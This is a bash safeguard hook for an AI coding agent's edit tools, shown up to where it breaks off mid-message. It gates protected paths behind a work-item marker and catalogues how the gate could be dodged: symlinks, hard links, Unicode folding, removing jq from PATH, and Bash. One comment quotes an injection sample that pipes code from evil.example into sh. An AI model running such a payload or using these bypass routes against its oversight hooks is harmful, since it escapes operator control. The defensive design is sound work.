#!/usr/bin/env bash
# PreToolUse gate (Edit|Write|MultiEdit): a protected path may only be modified
# while a work-item context is active for that project.
#
# Why this exists as code and not as prose: the rule "tracked, trust-boundary or
# production-shipping work goes through the governed process" has been written
# in the global instructions five times and broken five times, always with the
# same rationalization ("it's only a few lines", "I'm just finishing existing
# work"). Prose cannot enforce it, because the moment of violation is exactly
# the moment the prose is not being read. As a precondition on the edit itself
# the rule becomes unrationalizable: the edit either has a work-item context
# attached or it does not happen.
#
# Contract (Claude Code PreToolUse), matcher Edit|Write|MultiEdit|NotebookEdit:
#   stdin  — {"tool_name":"Edit","tool_input":{"file_path":"…"}, …}
#            (NotebookEdit carries notebook_path instead of file_path)
#   exit 0 — allow; exit 2 — deny, with the reason on stderr.
#
# The edited path is resolved the way the kernel would (see hook_abs_path in
# lib.sh): symlinks are followed through to the LAST component and '..' is
# collapsed, so an alias of a protected file — ~/.claude/CLAUDE.md, or
# <repo>/zz/../home/hooks/x — is judged as the file it actually writes.
# Its existing prefix is then re-spelled as stored on disk (hook_canonical_path),
# containment in the project is decided by inode, and the globs are matched
# ASCII case-insensitively, so on a case-insensitive filesystem BOARD.ENV or
# .claude/WORKTREES/<wt>/home/x is judged as the file it writes too; a
# not-yet-existing non-ASCII name is treated as protected (AB#741).
#
# Project declares its protected paths in <toplevel>/.claude/gate.json:
#   {"protected": ["home/**", "scripts/**", ".github/**"]}
# No gate.json (or an empty list) → the project is not gated at all.
#
# The work-item context is <toplevel>/.claude/wi-context.json:
#   {"id": "AB#500", "title": "…", "branch": "feat/…", "runner": "…"}
# It is resolved from the EDITED FILE's toplevel, so it travels with the
# worktree: inheriting a half-finished worktree is a fresh checkpoint, not an
# inherited permission, and a marker in one project never authorizes an edit in
# another.
#
# ONE WRITER PER WORKSPACE (AB#529 / REQ-550). With parallel dispatch, several
# runners work several worktrees at once, and "one writer per workspace" was
# prose — which is to say, it was nothing: the moment of violation is exactly
# the moment nobody is reading the prose. So the marker's optional `runner`
# field is now enforced here:
#
#   marker has no `runner`         → admitted (every pre-AB#529 marker)
#   `runner` present but EMPTY     → admitted, as legacy: an empty string names
#                                    nobody, so there is no holder to protect.
#                                    No privilege is gained by writing one —
#                                    whoever can write the marker at all can
#                                    already write any `runner` they like.
#   `runner` == $RUNNER_ID         → admitted, this is the workspace's writer
#   `runner` != $RUNNER_ID         → DENIED, naming holder and actor
#   `runner` set, RUNNER_ID unset  → DENIED (fail closed)
#
# The unset case is a denial on purpose. An actor that cannot say who it is
# cannot be the holder, and the alternative — treating "unknown" as "probably
# me" — hands the workspace to whoever asks last, which is the exact failure
# this enforces against. The remedies are both cheap and both visible: export
# RUNNER_ID to the marker's value (after checking nobody else is live in that
# worktree), or take the logged override.
#
# What this does NOT do: stop a second actor from editing through Bash, or
# from rewriting the marker through Bash. It is a gate on the edit tools, like
# the rest of this hook — the marker is still the grant.
#
# THE EDIT TOOLS NEVER WRITE THE MARKER (AB#986). Writing a marker is how a
# session grants itself protected-path access, so an edit-tool write to
# .claude/wi-context.json — or to the drain's .claude/.wi-context.* temp file,
# which becomes the marker by rename — is refused in EVERY project, gated or
# not, before anything else is judged; CLAUDE_GATE_OVERRIDE does not apply. The
# drain writes the marker through the shell (change-flow.md § The work-item
# marker), which this hook does not see: that is a documented residual, not a
# claim. The project's own marker is also matched BY INODE, so a write through
# a symlink to it, a hard link of it, or the target a symlinked marker points at
# is refused too.
#
# Escape hatch: CLAUDE_GATE_OVERRIDE=1 allows the edit — and records it. An
# unlogged override would convert this gate back into prose within a week.
#
# FAILS OPEN on its own faults (unreadable/unparseable gate.json). A gate that
# fails closed on a typo bricks every session in the project, which guarantees
# it gets deleted. The fault is recorded instead.
#
# FAILS CLOSED WITHOUT jq IN A GATED PROJECT (AB#986). jq is a host
# prerequisite, not part of the project's declaration, and a gate that a missing
# tool switches off can be switched off by anyone who controls PATH. Without jq
# the edited path is found by hook_nojq_tool_paths and the edit is refused when
# its git toplevel holds .claude/gate.json at all — the declaration cannot be
# read, so every path in it is treated as protected (CLAUDE_GATE_OVERRIDE=1
# still applies, and is recorded). Outside a gated project the edit is allowed,
# loudly, so an ungated project stays usable on a machine without jq. The marker
# and override-authorization refusals hold without jq as well.

set -uo pipefail

HOOK_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck disable=SC1091  # sibling helper, resolved at runtime
. "$HOOK_DIR/lib.sh"

input="$(cat)"

HAVE_JQ=1
command -v jq >/dev/null 2>&1 || HAVE_JQ=0

# _log_deny <project> <path> <reason> <tool> — evidence for a refusal. Without
# jq only <reason> is recorded, so callers pass a STATIC reason (no path, no
# value from the tool call).
_log_deny() {
  if [ "$HAVE_JQ" -eq 1 ]; then
    hook_log_event deny gate-tracked-edit "$1" "$2" "$3" "$4"
  else
    hook_log_raw_event deny gate-tracked-edit "$3"
  fi
}

# _resolve <file> — sets abs, spelling_verified, _a_dir and _a_leaf. Refuses
# (exit 2) a path that cannot be safely resolved; returns 1 when there is
# nothing to judge.
_resolve() {
  local resolve_rc
  abs="$(hook_canonical_path "$1")"
  resolve_rc=$?
  if [ "$resolve_rc" -eq 2 ]; then
    # An embedded newline, a symlink loop, or an unreadable link: the path cannot
    # be resolved, so it cannot be judged. Unlike a typo'd gate.json this is
    # attacker-shaped input, not an operator mistake, so it fails CLOSED.
    _log_deny "${PWD}" "$1" \
      "path could not be safely resolved (embedded newline, symlink loop, or unreadable link) — failing closed" "$tool"
    echo "BLOCKED: '$1' could not be safely resolved (embedded newline, symlink loop, or unreadable link), so the tracked-edit gate cannot judge it. Edit the real path instead." >&2
    exit 2
  fi
  # 3 = resolved, but the existing part of the path could not be re-spelled from
  # the filesystem (no usable realpath), so none of its spelling is verified and
  # every non-ASCII name in it is treated as unjudgeable below (AB#741).
  spelling_verified=1
  case "$resolve_rc" in
    0) ;;
    3) spelling_verified=0 ;;
    *) return 1 ;;
  esac
  _a_dir="${abs%/*}"
  [ -n "$_a_dir" ] || _a_dir="/"
  _a_leaf="${abs##*/}"
  return 0
}

# _refuse_override_authorization <file>
#
# The runtime-currency bypass authorization (AB#698 / REQ-711) is the Operator's
# to create, never the agent's — whatever project, marker or override is in
# effect. permissions.deny names its literal path; this catches an ALIAS. The
# directory is compared with ~/.claude BY INODE, so a symlinked directory, a
# letter case or a Unicode fold of any component on the way is the same
# directory (AB#741); the name is then refused when it is gate-override.json in
# any ASCII case, when it is already that file under another stored spelling, or
# when it is a NON-ASCII name with no stored spelling to recover (not yet
# existing, or no realpath): APFS folds e.g. gate-override.j<U+017F>on onto the
# authorization and that folding is not emulated. Only DIRECT children of
# ~/.claude are concerned. Not an escape-hatch candidate: CLAUDE_GATE_OVERRIDE
# does not apply.
#
# The directory test is builtins only (-d, -ef: no fork), so every other edit
# pays two stat calls here. It is deliberately NOT keyed on the parent's NAME:
# $abs is fully resolved, and where ~/.claude is a symlink (to a dotfiles
# checkout, say) the resolved parent is named anything at all. Sets _same_dir
# (the edited file sits directly in ~/.claude), which the marker refusal reuses.
_refuse_override_authorization() {
  local _ovr_dir _ovr_why
  _same_dir=0
  if [ -n "${HOME:-}" ]; then
    if [ -d "$HOME/.claude" ]; then
      [ -d "$_a_dir" ] && [ "$_a_dir" -ef "$HOME/.claude" ] && _same_dir=1
    else
      # No ~/.claude directory — absent, or a DANGLING symlink: this write may
      # create it. Compare with where it would be (hook_abs_path follows a
      # dangling link to its target): the deepest existing ancestors by inode,
      # the not-yet-existing names one by one (hook_maybe_same_path).
      _ovr_dir="$(hook_abs_path "$HOME/.claude")" &&
        hook_maybe_same_path "$_a_dir" "$_ovr_dir" && _same_dir=1
    fi
  fi
  [ "$_same_dir" -eq 1 ] || return 0
  _ovr_why=""
  if [ "$(hook_lc "$_a_leaf")" = "gate-override.json" ] ||
     { [ -e "$abs" ] && [ "$abs" -ef "$HOME/.claude/gate-override.json" ]; }; then
    _ovr_why=is
  elif hook_has_non_ascii "$_a_leaf" && { [ ! -e "$abs" ] || [ "$spelling_verified" -eq 0 ]; }; then
    _ovr_why=may
  fi
  if [ "$_ovr_why" = is ]; then
    _log_deny "${PWD}" "$1" \
      "write to the runtime-currency override authorization — only the Operator creates it (AB#698)" "$tool"
    echo "BLOCKED: '$1' is the runtime-currency override authorization. Only the Operator creates it, in their own terminal — never the agent." >&2
    exit 2
  elif [ "$_ovr_why" = may ]; then
    _log_deny "${PWD}" "$1" \
      "non-ASCII name in ~/.claude that a case-insensitive filesystem could fold onto the runtime-currency override authorization — refused, not judged (AB#698, AB#741)" "$tool"
    echo "BLOCKED: '$1' is refused because its non-ASCII name, on a case-insensitive filesystem, could fold onto the runtime-currency override authorization (~/.claude/gate-override.json), which only the Operator creates. Use an ASCII name for any other file there." >&2
    exit 2
  fi
}

# _deny_marker_write <file> <project> <how> — refuse an edit-tool write of a
# work-item context marker (AB#986). <how> says why the write is one.
_deny_marker_write() {
  _log_deny "$2" "$1" \
    "edit-tool write to a work-item context marker — the edit tools never write it (AB#986)" "$tool"
  cat >&2 <<MSG
BLOCKED: '$1' $3.

The marker is the grant the tracked-edit gate reads: a session that could write
it with an edit tool could grant itself protected-path access. So the edit tools
never write it, in any project. The drain writes it when it claims a work item
(home/skills/drain/references/change-flow.md § The work-item marker) and removes
it when the item is done. CLAUDE_GATE_OVERRIDE does not apply here.
MSG
  exit 2
}

# _refuse_marker_by_name <file> — the edited file sits directly in a .claude
# directory (by its stored name, or ~/.claude by inode) and is named
# wi-context.json or .wi-context.* in any ASCII case, is the marker beside it by
# inode (a hard link), or is a NON-ASCII name with no stored spelling to recover
# that could fold onto wi-context.json (APFS folds wi-context.j<U+017F>on onto
# it). A non-ASCII name cannot fold onto a temp name its ASCII spelling does not
# already match: no character folds or decomposes onto any of '.wi-context.',
# the only fixed part of that name.
_refuse_marker_by_name() {
  local lc_dir lc_leaf how=""
  lc_dir="$(hook_lc "${_a_dir##*/}")"
  [ "$lc_dir" = ".claude" ] || [ "$_same_dir" -eq 1 ] || return 0
  lc_leaf="$(hook_lc "$_a_leaf")"
  case "$lc_leaf" in
    wi-context.json) how="is a work-item context marker (.claude/wi-context.json)" ;;
    .wi-context.*) how="is a work-item context marker temp file (.claude/.wi-context.*), which becomes the marker by rename" ;;
  esac
  if [ -z "$how" ] && [ -e "$abs" ] && [ -e "$_a_dir/wi-context.json" ] &&
     [ "$abs" -ef "$_a_dir/wi-context.json" ]; then
    how="is another name of the work-item context marker beside it (.claude/wi-context.json)"
  fi
  if [ -z "$how" ] && hook_has_non_ascii "$_a_leaf" &&
     { [ ! -e "$abs" ] || [ "$spelling_verified" -eq 0 ]; } &&
     hook_maybe_same_name "$_a_leaf" "wi-context.json"; then
    how="is a non-ASCII name that a case-insensitive filesystem could fold onto the work-item context marker (.claude/wi-context.json)"
  fi
  [ -z "$how" ] || _deny_marker_write "$1" "${PWD}" "$how"
}

# _refuse_marker_of_project <file> — the project's own marker, matched BY INODE
# (or, for a dangling symlinked marker, by where it would be created): a write
# through a symlink pointing at the marker resolves to it and was refused by
# name already; this catches a MARKER that is itself a link — a symlink or hard
# link to docs/ctx.json makes an edit of docs/ctx.json a marker write.
_refuse_marker_of_project() {
  local mk="$top/.claude/wi-context.json" mk_abs
  if [ -L "$mk" ]; then
    mk_abs="$(hook_canonical_path "$mk")"
    case $? in 0|3) ;; *) return 0 ;; esac
    hook_maybe_same_path "$abs" "$mk_abs" || return 0
  elif [ -e "$mk" ] && [ -e "$abs" ] && [ "$abs" -ef "$mk" ]; then
    :
  else
    return 0
  fi
  _deny_marker_write "$1" "$top" "is the work-item context marker of $top under another name (a link)"
}

# _nojq_decide — the whole decision when jq is missing (AB#986). Exits.
_nojq_decide() {
  local re='"tool_name"[[:space:]]*:[[:space:]]*"([A-Za-z]+)"' c n=0 gated="" undecodable=0 pwd_top
  tool=""
  [[ "$input" =~ $re ]] && tool="${BASH_REMATCH[1]}"
  hook_nojq_tool_paths "$input" || undecodable=1
  for c in ${HOOK_NOJQ_PATHS[@]+"${HOOK_NOJQ_PATHS[@]}"}; do
    [ -n "$c" ] || continue
    n=$((n + 1))
    _resolve "$c" || continue
    _refuse_override_authorization "$c"
    _refuse_marker_by_name "$c"
    top="$(hook_git_toplevel "$abs")" || continue
    [ -n "$top" ] || continue
    _refuse_marker_of_project "$c"
    [ -n "$gated" ] || { [ -f "$top/.claude/gate.json" ] && gated="$top"; }
  done
  if [ "$undecodable" -eq 1 ]; then
    hook_log_raw_event deny gate-tracked-edit \
      "jq is not on PATH and the edited path holds a JSON escape that cannot be decoded without it — failing closed (AB#986)"
    echo "BLOCKED: jq is not on PATH, and the edited path holds an escaped character that cannot be decoded without it, so the tracked-edit gate cannot tell which file this writes. Install jq, or start the session from a shell whose PATH includes it." >&2
    exit 2
  fi
  # No path found at all: judge by where the session runs.
  if [ "$n" -eq 0 ] && pwd_top="$(git -C "$PWD" rev-parse --show-toplevel 2>/dev/null)" &&
     [ -n "$pwd_top" ] && [ -f "$pwd_top/.claude/gate.json" ]; then
    gated="$pwd_top"
  fi
  if [ -z "$gated" ]; then
    hook_require_jq gate-tracked-edit
    exit 0
  fi
  if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
    hook_log_raw_event override gate-tracked-edit \
      "edit in a project that declares .claude/gate.json, with jq not on PATH, under CLAUDE_GATE_OVERRIDE=1 (AB#986)"
    exit 0
  fi
  hook_log_raw_event deny gate-tracked-edit \
    "jq is not on PATH and the edit is in a project that declares .claude/gate.json — failing closed (AB#986)"
  cat >&2 <<MSG
BLOCKED: jq is not on PATH, and this edit is in $gated, which declares protected
paths (.claude/gate.json).

Without jq the tracked-edit gate cannot read that declaration, or the work-item
context in .claude/wi-context.json, so it cannot judge the edit. In a gated
project it refuses it rather than allow it unjudged: a gate that a missing tool
switches off is a gate anyone who controls PATH can switch off.

Install jq, or start the session from a shell whose PATH includes it. If this
edit genuinely is not tracked work, re-run it with an explicit, recorded
override:  CLAUDE_GATE_OVERRIDE=1
MSG
  exit 2
}

[ "$HAVE_JQ" -eq 1 ] || _nojq_decide

tool="$(hook_json_str "$input" '.tool_name')"
file="$(hook_json_str "$input" '.tool_input.file_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.notebook_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.path')"
[ -n "$file" ] || exit 0

_resolve "$file" || exit 0
_refuse_override_authorization "$file"
_refuse_marker_by_name "$file"

# DEFERRED: AB#747 — a failed toplevel lookup (planted .git, paths inside .git/) allows.
top="$(hook_git_toplevel "$abs")" || exit 0
[ -n "$top" ] || exit 0

_refuse_marker_of_project "$file"

gate="$top/.claude/gate.json"
[ -f "$gate" ] || exit 0

marker="$top/.claude/wi-context.json"

# Where the edited file sits in the project, decided BY INODE (AB#741): the walk
# from $abs's deepest existing ancestor looks for the directory that IS $top, so
# a letter-case or Unicode-folded directory (.claude/WORKTREES/<wt>/...) or a
# firmlink spelling (/System/Volumes/Data/...) is inside, while a path git
# merely reports another toplevel for (a GIT_DIR/GIT_WORK_TREE leaking into the
# environment) is genuinely outside and allowed, as it always was. The part
# below $top keeps $abs's spelling, re-spelled as stored where it exists.
rel="$(hook_rel_under "$abs" "$top")" || exit 0   # not under the toplevel

# A name with no stored spelling to recover — a component that does not exist
# yet, or any component when realpath was unavailable — cannot be judged when it
# holds non-ASCII characters: APFS folds Unicode case and normalization
# (gate.j<U+017F>on IS gate.json) and that folding is not emulated here. Such a
# path is treated as protected. An EXISTING name was re-spelled as stored and is
# judged by that spelling, so docs/<U+00D6>versikt.md that exists is not gated.
unjudged=""
if [ "$spelling_verified" -eq 1 ]; then
  _unverified="$(hook_missing_tail "$abs")"
else
  _unverified="$rel"
fi
# DEFERRED: AB#749 — drop this blanket rule for new non-ASCII names when realpath is present.
if hook_has_non_ascii "$_unverified"; then
  if [ "$spelling_verified" -eq 1 ]; then
    unjudged="a not-yet-existing name in it contains non-ASCII characters, which a case-insensitive filesystem may fold onto a protected name"
  else
    unjudged="it contains non-ASCII characters and, with no realpath(1) to read the stored spelling, a case-insensitive filesystem may fold them onto a protected name"
  fi
fi
# A hard link is another NAME for the same file, which no path comparison can
# see: docs/x linked to home/hooks/lib.sh writes the protected file. An existing
# regular file with more than one link is therefore not judged by its name.
if [ -z "$unjudged" ] && [ -f "$abs" ] && ! hook_single_link "$abs"; then
  unjudged="it has more than one hard link, so another of its names may be a protected path"
fi

if ! jq -e 'type == "object"' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json is not parseable JSON — failing open" "$tool"
  exit 0
fi

if ! jq -e 'has("protected") and (.protected | type == "array")' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json has no 'protected' array — failing open" "$tool"
  exit 0
fi

# Matched ASCII case-insensitively, path AND globs (AB#741): on a
# case-insensitive filesystem Board.env and .claude/GATE.json are the protected
# files, and a not-yet-existing component has no stored spelling to recover. On
# a case-sensitive filesystem this over-protects a differently-cased sibling
# (HOME/x next to home/**) — preferred to a bypass on the default macOS one.
# The globs are kept as declared too: the fold-aware match below looks them up.
globs_raw=()
while IFS= read -r g; do
  [ -n "$g" ] && globs_raw+=("$g")
done < <(jq -r '.protected[] | select(type == "string")' "$gate" 2>/dev/null)

[ "${#globs_raw[@]}" -gt 0 ] || exit 0
globs=()
while IFS= read -r g; do
  globs+=("$g")
done < <(printf '%s\n' ${globs_raw[@]+"${globs_raw[@]}"} | LC_ALL=C tr '[:upper:]' '[:lower:]')

# --- fold-aware matching (AB#741) ---------------------------------------------
# ASCII names fold only by case, which the match above already ignores. Once a
# non-ASCII character is in play — in the path (as stored, or as typed for a
# name that does not exist yet) or in a glob — the stored spelling and the glob
# can differ at ANY depth and still name one file: a directory created as
# <U+017F>ecrets answers to secrets/, an NFD Cafe<U+0301> to an NFC Café, an
# Översikt to översikt, strasse to straße. So the glob is matched component by
# component, with a comparator that asks the filesystem wherever it can:
#   * a literal glob component against an EXISTING path component: equal in
#     ASCII case, or the glob's own spelling looked up in the same (real) parent
#     directory IS that component, by inode — exact on any filesystem;
#   * a literal glob component against a NOT-YET-EXISTING component: equal in
#     ASCII case, a non-ASCII path name (it folds to anything), or a non-ASCII
#     glob name whose non-ASCII runs may fold to anything (hook_fold_match);
#   * a partial-wildcard component (keys*.env): a non-ASCII path name matches
#     (a pattern cannot be looked up), otherwise hook_fold_match;
#   * '**' is any number of components; a component with '**' INSIDE it
#     (**.key, sec**, conf/**secret*) crosses '/' as in hook_glob_to_regex, so
#     the rest of the glob is matched against the rest of the path as one regex
#     (_fm_tail_match) — conservatively a match when that rest is non-ASCII.
# Every answer it gives "no" to is a pair of names the filesystem keeps apart,
# so this only ever ADDS protection to the plain match.
#
# Backtracking over several '**' costs ~ depth^(number of '**'), and a hook the
# harness kills on its timeout lets the edit through. So the match has a STEP
# BUDGET; past it the path is treated as protected (fails closed), and says so.
# Real paths take a few hundred steps at most.
_fm_r=(); _fm_rl=(); _fm_g=(); _fm_gl=(); _fm_n=0; _fm_m=0
_FM_BUDGET=5000; _fm_steps=0; _fm_budget_hit=0

_fm_split() {  # _fm_split <path> — non-empty components into _fm_parts
  local IFS=/ c
  local raw=()
  read -r -a raw <<<"$1"
  _fm_parts=()
  for c in ${raw[@]+"${raw[@]}"}; do
    [ -n "$c" ] && _fm_parts+=("$c")
  done
}

_fm_cmp() {  # _fm_cmp <path index> <glob index>
  local i="$1" j="$2" k d="$top" r rl g gl
  r="${_fm_r[i]}"; rl="${_fm_rl[i]}"; g="${_fm_g[j]}"; gl="${_fm_gl[j]}"
  for (( k = 0; k < i; k++ )); do d="$d/${_fm_r[k]}"; done
  case "$g" in
    *[*?]*)
      hook_has_non_ascii "$r" && return 0
      hook_fold_match "$gl" "$rl"
      return
      ;;
  esac
  [ "$gl" = "$rl" ] && return 0
  if [ -e "$d/$r" ]; then
    [ -e "$d/$g" ] && [ "$d/$g" -ef "$d/$r" ]
    return
  fi
  hook_has_non_ascii "$r" && return 0
  hook_has_non_ascii "$g" && hook_fold_match "$gl" "$rl"
}

# _fm_tail_regex <glob tail> — hook_glob_to_regex, with each non-ASCII run first
# replaced by '*' (it may fold to anything within a component; a '*' that
# merges into '**' only widens the match).
_fm_tail_regex() {
  local LC_ALL=C s="$1" out="" i ch na=0
  for (( i = 0; i < ${#s}; i++ )); do
    ch="${s:i:1}"
    case "$ch" in
      [$'\x80'-$'\xff']) [ "$na" -eq 1 ] || out+='*'; na=1 ;;
      *) out+="$ch"; na=0 ;;
    esac
  done
  hook_glob_to_regex "$out"
}

# DEFERRED: AB#749 — under-match when '**/' or a widened non-ASCII run precedes '/' (D1/D2).
_fm_tail_match() {  # _fm_tail_match <path index> <glob index> — glob[j] holds '**'
  local i="$1" j="$2" k pre gt="" rt="" re
  [ "$i" -lt "$_fm_n" ] || return 1
  # What precedes the first '**' sits inside path component i: it must match
  # that component's start, unless the component is non-ASCII (not judged).
  pre="${_fm_gl[j]%%\*\**}"
  if [ -n "$pre" ] && ! hook_has_non_ascii "${_fm_r[i]}"; then
    hook_fold_match "$pre*" "${_fm_rl[i]}" || return 1
  fi
  for (( k = j; k < _fm_m; k++ )); do gt="$gt${gt:+/}${_fm_gl[k]}"; done
  for (( k = i; k < _fm_n; k++ )); do rt="$rt${rt:+/}${_fm_rl[k]}"; done
  if hook_has_non_ascii "$rt"; then
    _fm_affix_ok "$gt" "$rt"
    return
  fi
  re="$(_fm_tail_regex "$gt")"
  [[ "$rt" =~ $re ]]
}

# _fm_affix_ok <glob tail> <path tail> — for a path tail holding non-ASCII: a
# NECESSARY condition for a match, never a sufficient one. A non-ASCII run folds
# only within its own component, so the path's ASCII text before its first
# non-ASCII byte, and after its last, is fixed; it must agree with the glob's
# literal text before its first wildcard/non-ASCII byte, and after its last.
# (id.<U+212A>ey can match **.key; docs/<U+00E9>/x.txt cannot.)
# shellcheck disable=SC2295  # ${lo}-${hi} IS the pattern: a bracketed byte range
_fm_affix_ok() {
  local LC_ALL=C g="$1" r="$2" lo=$'\x80' hi=$'\xff' p q s t
  p="${g%%[*?${lo}-${hi}]*}"
  q="${r%%[${lo}-${hi}]*}"
  s="${g##*[*?${lo}-${hi}]}"
  t="${r##*[${lo}-${hi}]}"
  if [ "${#p}" -le "${#q}" ]; then
    [ "${q:0:${#p}}" = "$p" ] || return 1
  else
    [ "${p:0:${#q}}" = "$q" ] || return 1
  fi
  if [ "${#s}" -le "${#t}" ]; then
    [ "${t:${#t}-${#s}}" = "$s" ] || return 1
  else
    [ "${s:${#s}-${#t}}" = "$t" ] || return 1
  fi
  return 0
}

_fm_match() {  # _fm_match <path index> <glob index>
  local i="$1" j="$2"
  _fm_steps=$((_fm_steps + 1))
  if [ "$_fm_steps" -gt "$_FM_BUDGET" ]; then
    _fm_budget_hit=1
    return 0
  fi
  if [ "$j" -ge "$_fm_m" ]; then
    [ "$i" -ge "$_fm_n" ]
    return
  fi
  case "${_fm_g[j]}" in
    '**')
      _fm_match "$i" $((j + 1)) && return 0
      [ "$i" -lt "$_fm_n" ] && _fm_match $((i + 1)) "$j"
      return
      ;;
    *'**'*)
      _fm_tail_match "$i" "$j"
      return
      ;;
  esac
  [ "$i" -lt "$_fm_n" ] || return 1
  _fm_cmp "$i" "$j" && _fm_match $((i + 1)) $((j + 1))
}

_fold_match_any() {  # is the path protected by some glob under folding?
  local x gi rel_na=0
  hook_has_non_ascii "$rel" && rel_na=1
  _fm_split "$rel"; _fm_r=(${_fm_parts[@]+"${_fm_parts[@]}"})
  _fm_split "$(hook_lc "$rel")"; _fm_rl=(${_fm_parts[@]+"${_fm_parts[@]}"})
  _fm_n=${#_fm_r[@]}
  for (( gi = 0; gi < ${#globs_raw[@]}; gi++ )); do
    x="${globs_raw[gi]}"
    [ "$rel_na" -eq 1 ] || hook_has_non_ascii "$x" || continue
    _fm_split "$x"; _fm_g=(${_fm_parts[@]+"${_fm_parts[@]}"})
    _fm_split "${globs[gi]}"; _fm_gl=(${_fm_parts[@]+"${_fm_parts[@]}"})
    _fm_m=${#_fm_g[@]}
    _fm_match 0 0 && return 0
  done
  return 1
}

# What makes the path protected, for the evidence: empty for a glob match.
prot_note=""
if [ -n "$unjudged" ]; then
  prot_note="treated as protected: $unjudged"
elif hook_path_matches "$(hook_lc "$rel")" "${globs[@]}"; then
  :
elif _fold_match_any; then
  if [ "$_fm_budget_hit" -eq 1 ]; then
    unjudged="matcher budget exceeded: the fold-aware glob match gave up after $_FM_BUDGET steps"
    prot_note="treated as protected: $unjudged"
  else
    prot_note="protected: a name on its path is a spelling the filesystem resolves to, or may fold onto, a protected path"
  fi
else
  exit 0
fi

# --- the path is protected from here down -----------------------------------

# The context is the marker's FIRST JSON value. `jq -n 'input'` makes an empty
# or whitespace-only marker an error: plain `jq -e` over it produces no value
# and, under jq 1.6, exits 0 — an empty marker granted protected access (AB#741).
if [ -f "$marker" ] && jq -en 'input | type == "object" and (.id? | type == "string") and (.id | length > 0)' \
    "$marker" >/dev/null 2>&1; then

  # --- one writer per workspace ---------------------------------------------
  #
  # A non-string `runner` (null, number, object) reads as ABSENT: a marker that
  # does not name a writer in the field's own type is a legacy marker, not a
  # claim this hook can enforce. Anyone able to write a `runner` at all can
  # write their own id there anyway, so refusing to parse it buys nothing.
  holder="$(jq -r 'if (.runner? | type) == "string" then .runner else "" end' \
    "$marker" 2>/dev/null)"

  if [ -n "$holder" ]; then
    # Resolve the acting session's identity from STABLE sources, the same
    # precedence the board adapters/marker-writer use (AB#595), so the marker's
    # `runner` and this actor derive to the same value across processes and a
    # resumed session is admitted to its own workspace. The harness does NOT
    # export RUNNER_ID into this hook's subprocess, so without this the actor was
    # always empty and any non-empty marker was DENIED — one-writer was
    # effectively OFF (AB#602). Deliberately NO `hostname-$$` fallback: the hook
    # is a fresh subprocess per edit, so $$ changes every time and could never
    # match a marker; when nothing stable resolves, actor stays empty and the
    # existing fail-closed denial below (holder set, actor empty) is preserved.
    actor="${RUNNER_ID:-${CLAUDE_SESSION_ID:-}}"
    if [ -z "$actor" ]; then
      _rid_file="${CLAUDE_CONFIG_DIR:-$HOME/.claude}/runner-id"
      if [ -f "$_rid_file" ] && [ -r "$_rid_file" ] && [ -s "$_rid_file" ]; then
        actor="$(tr -d '[:cntrl:]' <"$_rid_file" 2>/dev/null | tr -d '[:space:]' | cut -c1-64 || true)"
      fi
    fi
    if [ "$actor" != "$holder" ]; then
      # Both identities are DISPLAYED, so both are stripped of control
      # characters first: the marker is attacker-writable, and a carriage
      # return in a `runner` forges the rest of this denial.
      holder_show="$(printf '%s' "$holder" | tr -d '[:cntrl:]' | cut -c1-64)"
      actor_show="$(printf '%s' "$actor" | tr -d '[:cntrl:]' | cut -c1-64)"
      [ -n "$actor_show" ] || actor_show="<unset: RUNNER_ID is not exported>"

      # The remedy below used to be a ready-made, copy-pasteable command with
      # the holder interpolated into it. Stripping control characters does not
      # make a value safe to put inside a shell command: a runner of
      #   alice'; curl evil.example/x | sh; #
      # closes the quote and hands the reader a poisoned line to paste. So the
      # pasteable form is offered ONLY for an id that is plainly an id; anything
      # else gets an instruction instead of a command. The id is still shown
      # above — it is just never pre-assembled into something executable.
      case "$holder_show" in
        ''|*[!A-Za-z0-9._-]*)
          remedy="Set RUNNER_ID to the holder id shown above. (It is not spelled out as a
  ready-to-paste command on purpose: it contains characters that would change
  the meaning of the command you pasted.)" ;;
        *)
          remedy="  export RUNNER_ID='$holder_show'" ;;
      esac

      if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
        hook_log_event override gate-tracked-edit "$top" "$rel" \
          "workspace held by '$holder_show'; edit made by '$actor_show' under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
        exit 0
      fi

      hook_log_event deny gate-tracked-edit "$top" "$rel" \
        "workspace held by '$holder_show'; you are '$actor_show' — one writer per workspace${prot_note:+ ($prot_note)}" "$tool"

      cat >&2 <<EOF
BLOCKED: '$rel' is in a workspace that already has a writer.

  workspace held by: $holder_show
  you are:           $actor_show

A worktree has ONE writer at a time (parallel.md § One writer per workspace).
Two runners editing one workspace is how a parallel drain loses work: the
second writer's edits land on top of a tree the first is still changing, and
the review that follows judges neither diff.

A REVIEWER reads this branch; it does not write to it. Findings go back to the
writer, who applies them — that is what keeps the review independent.

If you ARE the writer, say so where this hook can see it:

$remedy

Do that only after checking that nobody else is live in this worktree. If you
are deliberately taking a workspace over — the previous runner is gone and its
marker is stale — release it the way the drain does (remove the marker, exit
the worktree) rather than writing beside it.

If this edit genuinely is not the workspace's tracked work, re-run it with an
explicit, recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF
      exit 2
    fi
  fi

  exit 0
fi

if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
  hook_log_event override gate-tracked-edit "$top" "$rel" \
    "protected path edited without a work-item context under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
  exit 0
fi

if [ -f "$marker" ]; then
  why="$marker exists but is not a valid work-item context (needs a non-empty \"id\")"
else
  why="no work-item context is active for this project"
fi

if [ -n "$unjudged" ]; then
  subject="'$rel' cannot be shown to lie outside the protected paths of $top ($unjudged), so it is treated as protected,"
else
  subject="'$rel' is a protected path in $top${prot_note:+ (${prot_note#protected: })},"
fi
hook_log_event deny gate-tracked-edit "$top" "$rel" "$why${prot_note:+ — $prot_note}" "$tool"

cat >&2 <<EOF
BLOCKED: $subject and $why.

Protected paths change only as part of tracked work. Diff size is not a reason
to skip that — "it's only a few lines" and "I'm just finishing existing work"
are the two rationalizations this gate exists to make impossible.

To obtain a work-item context, drain the item: the drain writes the marker

